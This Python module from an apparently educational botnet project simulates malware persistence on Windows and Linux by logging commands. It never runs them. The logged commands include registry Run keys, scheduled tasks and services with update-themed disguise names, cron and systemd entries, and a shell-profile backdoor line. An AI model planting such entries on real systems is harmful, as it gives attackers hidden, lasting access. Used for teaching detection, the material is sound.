"""
Educational Botnet - Persistence Mechanisms
WARNING: FOR EDUCATIONAL USE ONLY IN CONTROLLED ENVIRONMENTS
UNAUTHORIZED USE IS ILLEGAL

This module demonstrates various persistence techniques across platforms.
All implementations include safety controls and educational warnings.
"""

import os
import sys
import platform
import subprocess
import tempfile
import logging
from pathlib import Path

logger = logging.getLogger(__name__)

class PersistenceMechanisms:
    def __init__(self, config=None):
        self.config = config or {}
        self.platform = platform.system().lower()
        self.educational_mode = self.config.get('education', {}).get('demonstration_mode', True)
        
        if self.educational_mode:
            self._show_educational_warning()
    
    def _show_educational_warning(self):
        """Display educational warning about persistence techniques"""
        warning = """
        ═══════════════════════════════════════════════════════════════
        EDUCATIONAL WARNING: PERSISTENCE MECHANISMS DEMONSTRATION
        
        This module demonstrates malware persistence techniques for
        educational purposes only. These techniques are commonly used
        by real malware and understanding them is crucial for defense.
        
        ⚠️  DO NOT USE ON PRODUCTION SYSTEMS
        ⚠️  ONLY USE IN CONTROLLED EDUCATIONAL ENVIRONMENTS
        ⚠️  ENSURE PROPER CLEANUP AFTER DEMONSTRATIONS
        ═══════════════════════════════════════════════════════════════
        """
        print(warning)
        logger.warning("Persistence mechanisms demonstration started in educational mode")
    
    def demonstrate_windows_persistence(self):
        """Demonstrate Windows persistence techniques (simulation only)"""
        if self.platform != 'windows':
            logger.info("Windows persistence demo requested on non-Windows system")
            return False
        
        logger.info("Demonstrating Windows persistence techniques...")
        
        # Registry Startup (simulation)
        self._simulate_registry_startup()
        
        # Scheduled Task (simulation)  
        self._simulate_scheduled_task()
        
        # Service Installation (simulation)
        self._simulate_service_installation()
        
        return True
    
    def _simulate_registry_startup(self):
        """Simulate registry startup persistence (educational only)"""
        logger.info("DEMO: Registry startup persistence technique")
        
        registry_paths = [
            r"HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Run",
            r"HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Run",
            r"HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\RunOnce"
        ]
        
        for path in registry_paths:
            logger.info(f"DEMO: Would add entry to {path}")
            # In real malware: reg add "{path}" /v "UpdateCheck" /d "malware.exe" /f
        
        print("✓ Registry startup persistence technique demonstrated")
    
    def _simulate_scheduled_task(self):
        """Simulate scheduled task persistence (educational only)"""
        logger.info("DEMO: Scheduled task persistence technique")
        
        task_command = '''
        schtasks /create /tn "SystemUpdate" /tr "C:\\Windows\\System32\\calc.exe" 
        /sc daily /st 09:00 /ru SYSTEM
        '''
        
        logger.info(f"DEMO: Would create scheduled task with command: {task_command.strip()}")
        print("✓ Scheduled task persistence technique demonstrated")
    
    def _simulate_service_installation(self):
        """Simulate service installation persistence (educational only)"""
        logger.info("DEMO: Service installation persistence technique")
        
        service_commands = [
            'sc create "WindowsUpdateSvc" binpath= "C:\\Windows\\System32\\calc.exe"',
            'sc config "WindowsUpdateSvc" start= auto',
            'sc description "WindowsUpdateSvc" "Windows Update Helper Service"'
        ]
        
        for cmd in service_commands:
            logger.info(f"DEMO: Would execute: {cmd}")
        
        print("✓ Service installation persistence technique demonstrated")
    
    def demonstrate_linux_persistence(self):
        """Demonstrate Linux persistence techniques (simulation only)"""
        if self.platform != 'linux':
            logger.info("Linux persistence demo requested on non-Linux system")
            return False
        
        logger.info("Demonstrating Linux persistence techniques...")
        
        # Cron job (simulation)
        self._simulate_cron_job()
        
        # Systemd service (simulation)
        self._simulate_systemd_service()
        
        # Profile modification (simulation)
        self._simulate_profile_modification()
        
        return True
    
    def _simulate_cron_job(self):
        """Simulate cron job persistence (educational only)"""
        logger.info("DEMO: Cron job persistence technique")
        
        cron_entries = [
            "0 */6 * * * /tmp/.hidden/update_check",
            "@reboot /tmp/.hidden/startup_script",
            "*/15 * * * * /bin/sh /tmp/.hidden/heartbeat"
        ]
        
        for entry in cron_entries:
            logger.info(f"DEMO: Would add cron entry: {entry}")
        
        print("✓ Cron job persistence technique demonstrated")
    
    def _simulate_systemd_service(self):
        """Simulate systemd service persistence (educational only)"""
        logger.info("DEMO: Systemd service persistence technique")
        
        service_content = '''
[Unit]
Description=System Update Service
After=network.target

[Service]
Type=simple
ExecStart=/bin/bash /tmp/.hidden/service_script
Restart=always
User=nobody

[Install]
WantedBy=multi-user.target
        '''
        
        logger.info("DEMO: Would create systemd service file:")
        logger.info(service_content)
        logger.info("DEMO: Would execute: systemctl enable malware.service")
        logger.info("DEMO: Would execute: systemctl start malware.service")
        
        print("✓ Systemd service persistence technique demonstrated")
    
    def _simulate_profile_modification(self):
        """Simulate shell profile modification (educational only)"""
        logger.info("DEMO: Profile modification persistence technique")
        
        profile_files = [
            "~/.bashrc",
            "~/.profile", 
            "~/.bash_profile",
            "/etc/profile"
        ]
        
        injection_code = 'nohup /tmp/.hidden/backdoor >/dev/null 2>&1 &'
        
        for profile in profile_files:
            logger.info(f"DEMO: Would append to {profile}: {injection_code}")
        
        print("✓ Profile modification persistence technique demonstrated")
    
    def demonstrate_cross_platform_persistence(self):
        """Demonstrate cross-platform persistence techniques"""
        logger.info("Demonstrating cross-platform persistence techniques...")
        
        # Fileless memory execution (simulation)
        self._simulate_fileless_execution()
        
        # Script obfuscation (simulation)
        self._simulate_script_obfuscation()
        
        return True
    
    def _simulate_fileless_execution(self):
        """Simulate fileless memory execution (educational only)"""
        logger.info("DEMO: Fileless memory execution technique")
        
        techniques = [
            "PowerShell in-memory execution",
            "Python bytecode execution from memory",
            "DLL injection into legitimate processes",
            "Process hollowing techniques"
        ]
        
        for technique in techniques:
            logger.info(f"DEMO: {technique}")
        
        print("✓ Fileless memory execution techniques demonstrated")
    
    def _simulate_script_obfuscation(self):
        """Simulate script obfuscation techniques (educational only)"""
        logger.info("DEMO: Script obfuscation techniques")
        
        # Example obfuscated payload (harmless)
        original = "print('Hello Educational Demo')"
        
        obfuscation_methods = [
            "Base64 encoding",
            "ROT13 encoding", 
            "Variable name randomization",
            "Dead code insertion",
            "Control flow obfuscation"
        ]
        
        for method in obfuscation_methods:
            logger.info(f"DEMO: {method}")
        
        # Demonstrate base64 encoding
        import base64
        encoded = base64.b64encode(original.encode()).decode()
        logger.info(f"DEMO: Original: {original}")
        logger.info(f"DEMO: Base64 encoded: {encoded}")
        
        print("✓ Script obfuscation techniques demonstrated")
    
    def cleanup_demonstration(self):
        """Clean up any demonstration artifacts"""
        logger.info("Cleaning up persistence demonstration artifacts...")
        
        cleanup_actions = [
            "Remove temporary files",
            "Clear demonstration registry entries (if any)",
            "Remove test cron jobs (if any)",
            "Clean up demonstration services (if any)"
        ]
        
        for action in cleanup_actions:
            logger.info(f"CLEANUP: {action}")
        
        print("✓ Persistence demonstration cleanup completed")
    
    def get_educational_summary(self):
        """Return educational summary of persistence techniques"""
        return {
            'windows_techniques': [
                'Registry modification (HKCU/HKLM Run keys)',
                'Scheduled tasks (schtasks)',
                'Service installation (sc commands)',
                'WMI event subscriptions',
                'Startup folder placement'
            ],
            'linux_techniques': [
                'Cron jobs (user and system crontab)',
                'Systemd services and timers',
                'Shell profile modification',
                'Init.d scripts (legacy systems)',
                'Kernel modules (advanced)'
            ],
            'cross_platform': [
                'Fileless memory execution',
                'Script and binary obfuscation', 
                'Process injection techniques',
                'Legitimate tool abuse (Living off the Land)',
                'Cloud and container persistence'
            ],
            'detection_methods': [
                'Registry monitoring',
                'File system monitoring',
                'Process monitoring',
                'Service enumeration',
                'Startup analysis tools'
            ]
        }

if __name__ == "__main__":
    # Educational demonstration
    persistence = PersistenceMechanisms()
    
    print("Starting Educational Persistence Demonstration...")
    
    # Demonstrate platform-specific techniques
    if platform.system().lower() == 'windows':
        persistence.demonstrate_windows_persistence()
    elif platform.system().lower() == 'linux':
        persistence.demonstrate_linux_persistence()
    
    # Always demonstrate cross-platform techniques
    persistence.demonstrate_cross_platform_persistence()
    
    # Show educational summary
    summary = persistence.get_educational_summary()
    print("\n" + "="*60)
    print("EDUCATIONAL SUMMARY: PERSISTENCE TECHNIQUES")
    print("="*60)
    
    for category, techniques in summary.items():
        print(f"\n{category.upper().replace('_', ' ')}:")
        for i, technique in enumerate(techniques, 1):
            print(f"  {i}. {technique}")
    
    # Cleanup
    persistence.cleanup_demonstration()